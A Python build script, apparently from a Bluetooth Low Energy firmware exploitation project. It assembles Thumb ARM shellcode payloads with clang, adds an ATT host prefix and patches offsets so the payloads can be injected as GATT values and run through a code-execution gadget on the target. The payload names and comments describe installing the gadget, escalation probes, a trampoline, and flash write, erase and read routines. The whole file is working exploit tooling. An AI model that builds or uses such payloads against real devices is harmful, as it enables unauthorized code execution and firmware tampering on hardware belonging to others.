#!/usr/bin/env python3
"""Assemble the Thumb (odd-pointer entry) v2 payloads with clang.

The live GATT value pointer is always odd (mbuf data + 3-byte ATT prefix),
so the gadget's `blx` enters Thumb mode at value-1 and the payloads must be
Thumb code with the 3-byte host prefix `e0 00 00`.  Because the routine
then runs at value+3 (== 2 mod 4), every literal-pool load would read two
bytes off; the sources therefore build all constants from
movs/lsls/adds.  Run emulate-ble-thumb-entry-v2.py afterwards: it executes
the assembled bytes against the real reference firmware, which catches
hand-built constant mistakes (the 2026-12-03 Thumb port built the stock
callback as 0x00822EE5 and its markers byte-reversed).

Outputs, for each source <name>.S:
  <name>.bin        Thumb routine only
  <name>-full.bin   e0 00 00 + routine   (what the host sends)

For `ota-v2-tharmprobe` and `ota-v2-modeprobe-thumb` the first of the two
`adds r1, #0` instructions is patched to `adds r1, #<len(prefix+routine)>`
so the forwarded event points at the 20-byte request the host appends.
"""

import hashlib
import struct
import subprocess
import tempfile
from pathlib import Path

HERE = Path(__file__).resolve().parent
PREFIX = bytes.fromhex("e00000")
# (source, patch kind).  "packet": the forwarded event's data pointer
# gets +len(prefix+routine) so it points at the appended 20-byte request.
# "header": the appended {address, length} header pointer gets the same
# offset.  None: nothing appended.
PAYLOADS = (
    ("ota-v2-thumb-armprobe", "packet"),   # install chain: gadget stays installed
    ("ota-v2-tharmprobe", "packet"),       # one-shot: restores the stock callback
    ("ota-v2-thumb-marker", None),
    ("ota-v2-modeprobe-thumb", "packet"),
    ("ota-v2-thumb-write", "header"),
    ("ota-v2-thumb-erase", "header"),
    ("ota-v2-thumb-read", "header"),
    ("ota-v2-thumb-finish", None),
    ("ota-v2-trampoline", None),       # slot-window jump into buffer P (see ota-v2-p-exec.py)
)
# "adds r1, #0" twice: halfwords 0x3100 0x3100, little-endian
PATCH_MARK = bytes.fromhex("00310031")
# "adds r4, r3, #0; adds r4, #0": halfwords 0x1C1C 0x3400
PATCH_MARK_HDR = bytes.fromhex("1c1c0034")
# Escalation probes.  Their historical .bin names hold the full host
# value (prefix + routine); they forward no packet.
TINY_PROBES = ("ota-v2-bxlr", "ota-v2-pushpop", "ota-v2-zerocb")


def text_section(obj_path):
    data = Path(obj_path).read_bytes()
    if data[:4] != b"\x7fELF" or data[4] != 1:
        raise ValueError(f"{obj_path}: not a 32-bit ELF")
    e_shoff, = struct.unpack_from("<I", data, 0x20)
    e_shentsize, e_shnum, e_shstrndx = struct.unpack_from("<HHH", data, 0x2E)
    shstr_off = struct.unpack_from(
        "<I", data, e_shoff + e_shentsize * e_shstrndx + 0x10)[0]
    for i in range(e_shnum):
        off = e_shoff + e_shentsize * i
        sh_name, sh_type, _f, _a = struct.unpack_from("<IIII", data, off)
        sh_offset, sh_size = struct.unpack_from("<II", data, off + 0x10)
        name = data[shstr_off + sh_name:shstr_off + sh_name + 16].split(b"\0")[0]
        if name == b".text" and sh_type != 8:  # SHT_NOBITS
            return data[sh_offset:sh_offset + sh_size]
    raise ValueError("no .text section")


def assemble(src):
    with tempfile.TemporaryDirectory() as tmp:
        obj = Path(tmp) / "payload.o"
        subprocess.run(
            ["clang", "--target=armv5te-none-eabi", "-c", str(src), "-o", str(obj)],
            check=True, capture_output=True)
        return text_section(obj)


def build(name, patch):
    code = bytearray(assemble(HERE / f"{name}.S"))
    appended = ""
    if patch:
        mark, imm_at = ((PATCH_MARK, 0) if patch == "packet"
                        else (PATCH_MARK_HDR, 2))
        idx = code.find(mark)
        if idx < 0 or code.find(mark, idx + 1) >= 0:
            raise SystemExit(f"{name}: could not find the unique patch mark")
        offset = len(PREFIX) + len(code)   # appended data follows the value
        if offset > 255:
            raise SystemExit(f"{name}: offset {offset} exceeds one byte")
        # "adds rX, #imm8" == halfword 0x3100/0x3400 | imm8 -> byte [imm8]
        code[idx + imm_at] = offset
        appended = " + 20 B packet" if patch == "packet" else " + header/data"
    full = PREFIX + bytes(code)
    (HERE / f"{name}.bin").write_bytes(bytes(code))
    (HERE / f"{name}-full.bin").write_bytes(full)
    print(f"{name}: routine {len(code)} B, host value {len(full)} B"
          f"{appended}  sha256={hashlib.sha256(full).hexdigest()}")
    return full


def build_tiny(name):
    full = PREFIX + assemble(HERE / f"{name}.S")
    (HERE / f"{name}.bin").write_bytes(full)
    print(f"{name}: host value {len(full)} B  "
          f"sha256={hashlib.sha256(full).hexdigest()}")


def main():
    for name, patch in PAYLOADS:
        build(name, patch)
    for name in TINY_PROBES:
        build_tiny(name)
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
